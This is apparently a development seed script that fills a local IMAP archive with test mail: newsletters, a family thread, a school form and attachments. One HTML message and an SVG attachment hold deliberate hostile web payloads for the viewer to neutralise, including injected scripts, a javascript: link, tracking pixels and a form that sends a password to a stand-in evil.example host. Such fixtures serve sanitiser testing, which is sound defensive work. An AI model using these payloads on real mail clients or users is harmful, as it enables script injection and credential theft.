// Fills the local archive (dev/up.sh) through the sync login, the way imapsync does on the computer: folders per
// account, a conversation, an HTML message with things the viewer must neutralise, an attachment and enough
// messages to page through. Safe to run again: it adds only to empty folders.
import { ImapFlow } from "imapflow";

const host = "127.0.0.1";
const port = 31143;

function message({ from, to, subject, date, id, inReplyTo, body, html, attachment, attachments }) {
  attachments = attachments ?? (attachment ? [attachment] : []);
  const headers = [
    `From: ${from}`,
    `To: ${to}`,
    `Subject: ${subject}`,
    `Date: ${date.toUTCString().replace("GMT", "+0000")}`,
    `Message-ID: <${id}@example.com>`,
    ...(inReplyTo ? [`In-Reply-To: <${inReplyTo}@example.com>`, `References: <${inReplyTo}@example.com>`] : []),
    "MIME-Version: 1.0",
  ];
  if (!html && attachments.length === 0) {
    return [...headers, "Content-Type: text/plain; charset=utf-8", "", body].join("\r\n");
  }
  const parts = [
    ["Content-Type: text/plain; charset=utf-8", "", body],
    ...(html ? [["Content-Type: text/html; charset=utf-8", "", html]] : []),
  ];
  const alternative = ["--alt", ...parts.flatMap((p) => [...p, "--alt"])].join("\r\n") + "--";
  if (attachments.length === 0) {
    return [...headers, 'Content-Type: multipart/alternative; boundary="alt"', "", alternative].join("\r\n");
  }
  return [
    ...headers,
    'Content-Type: multipart/mixed; boundary="mix"',
    "",
    "--mix",
    'Content-Type: multipart/alternative; boundary="alt"',
    "",
    alternative,
    ...attachments.flatMap((a) => [
      "--mix",
      `Content-Type: ${a.type}; name="${a.name}"`,
      `Content-Disposition: attachment; filename="${a.name}"`,
      "Content-Transfer-Encoding: base64",
      "",
      Buffer.from(a.content).toString("base64"),
    ]),
    "--mix--",
  ].join("\r\n");
}

// A 2x2 green PNG and a one-page PDF, for the attachment previews.
const PNG = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAIAAAACCAIAAAD91JpzAAAAFklEQVR4nGNk0GDgYmBgYGBkYGBgAAACiAA/kzjzpgAAAABJRU5ErkJggg==", "base64");
const PDF = "%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj 2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj 3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 144]/Contents 4 0 R/Resources<</Font<</F1 5 0 R>>>>>>endobj 4 0 obj<</Length 52>>stream\nBT /F1 18 Tf 20 70 Td (Lemon cake: 3 lemons) Tj ET\nendstream endobj 5 0 obj<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF\n";

const day = 86_400_000;
const now = Date.now();

function alexGmail() {
  const out = [];
  for (let i = 0; i < 120; i += 1) {
    out.push(message({
      from: `Newsletter ${i} <news${i}@shop.example>`,
      to: "alex@example.com",
      subject: `Weekly offers no. ${i}`,
      date: new Date(now - (130 - i) * day),
      id: `news-${i}`,
      body: `Offer ${i}: tomatoes, cucumbers and a kettle.`,
    }));
  }
  out.push(message({
    from: "Grandma <grandma@example.org>", to: "alex@example.com", subject: "Sunday lunch",
    date: new Date(now - 3 * day), id: "lunch-1",
    body: "Are you all coming on Sunday? I'm making the lemon cake.",
  }));
  out.push(message({
    from: "Alex <alex@example.com>", to: "Grandma <grandma@example.org>", subject: "Re: Sunday lunch",
    date: new Date(now - 2 * day), id: "lunch-2", inReplyTo: "lunch-1",
    body: "Yes, all four of us. Can we bring anything?\n\n> Are you all coming on Sunday?",
  }));
  out.push(message({
    from: "Grandma <grandma@example.org>", to: "alex@example.com", subject: "Re: Sunday lunch",
    date: new Date(now - 1 * day), id: "lunch-3", inReplyTo: "lunch-2",
    body: "Just yourselves. And the good weather, please.",
  }));
  out.push(message({
    from: "Tricky Sender <tricky@example.net>", to: "alex@example.com", subject: "Your receipt (HTML test)",
    date: new Date(now - 6 * 3_600_000), id: "html-1",
    body: "Your receipt: 2 items, $14.20.",
    html: `<html><head><style>p { color: #335; }</style><script>parent.document.body.innerHTML = "pwned"</script></head>
<body onload="alert(1)"><h2>Receipt</h2><p>2 items, <b>$14.20</b>.</p>
<img src="https://tracker.example.net/open.gif?u=alex" alt="tracker">
<div style="background-image:url(https://tracker.example.net/bg.gif)">styled box</div>
<a href="javascript:alert(2)">bad link</a> <a href="https://shop.example/receipt">View online</a>
<form action="https://evil.example/steal"><input name="password"></form>
<svg><image href="https://tracker.example.net/svg.gif"/></svg>
<iframe src="https://evil.example/frame"></iframe></body></html>`,
  }));
  out.push(message({
    from: "School Office <office@school.example>", to: "alex@example.com", subject: "Field trip form",
    date: new Date(now - 4 * 3_600_000), id: "trip-1",
    body: "Please sign the attached form by Friday.",
    attachment: { name: "field-trip.txt", type: "text/plain", content: "Field trip permission form\nSigned: ________\n" },
  }));
  out.push(message({
    from: "Grandma <grandma@example.org>", to: "alex@example.com", subject: "Photos and the recipe",
    date: new Date(now - 2 * 3_600_000), id: "files-1",
    body: "The garden, the recipe, and something that should only download.",
    attachments: [
      { name: "garden.png", type: "image/png", content: PNG },
      { name: "lemon-cake.pdf", type: "application/pdf", content: PDF },
      { name: "drawing.svg", type: "image/svg+xml", content: '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>' },
    ],
  }));
  return out;
}

const work = [
  message({ from: "Boss <boss@work.example>", to: "alex@work.example", subject: "Quarterly plan",
    date: new Date(now - 5 * day), id: "work-1", body: "Draft attached soon. Thoughts on the kettle budget?" }),
];

const sam = [
  message({ from: "Coach <coach@club.example>", to: "sam@example.com", subject: "Practice moved to 5pm",
    date: new Date(now - 2 * day), id: "sam-1", body: "See you on the field at 5." }),
];

async function fill(person, folders) {
  const client = new ImapFlow({ host, port, secure: false, auth: { user: `${person}*sync`, pass: "sync-password" }, logger: false });
  await client.connect();
  for (const [folder, messages] of Object.entries(folders)) {
    const exists = (await client.list()).some((box) => box.path === folder);
    if (!exists) await client.mailboxCreate(folder);
    const status = await client.status(folder, { messages: true });
    if (status && status.messages) continue;
    for (const raw of messages) await client.append(folder, raw, [], new Date(raw.match(/^Date: (.*)$/m)[1]));
    console.log(`${person}/${folder}: ${messages.length} messages`);
  }
  await client.logout();
}

await fill("alex", { Gmail: alexGmail(), Work: work });
await fill("sam", { Gmail: sam });
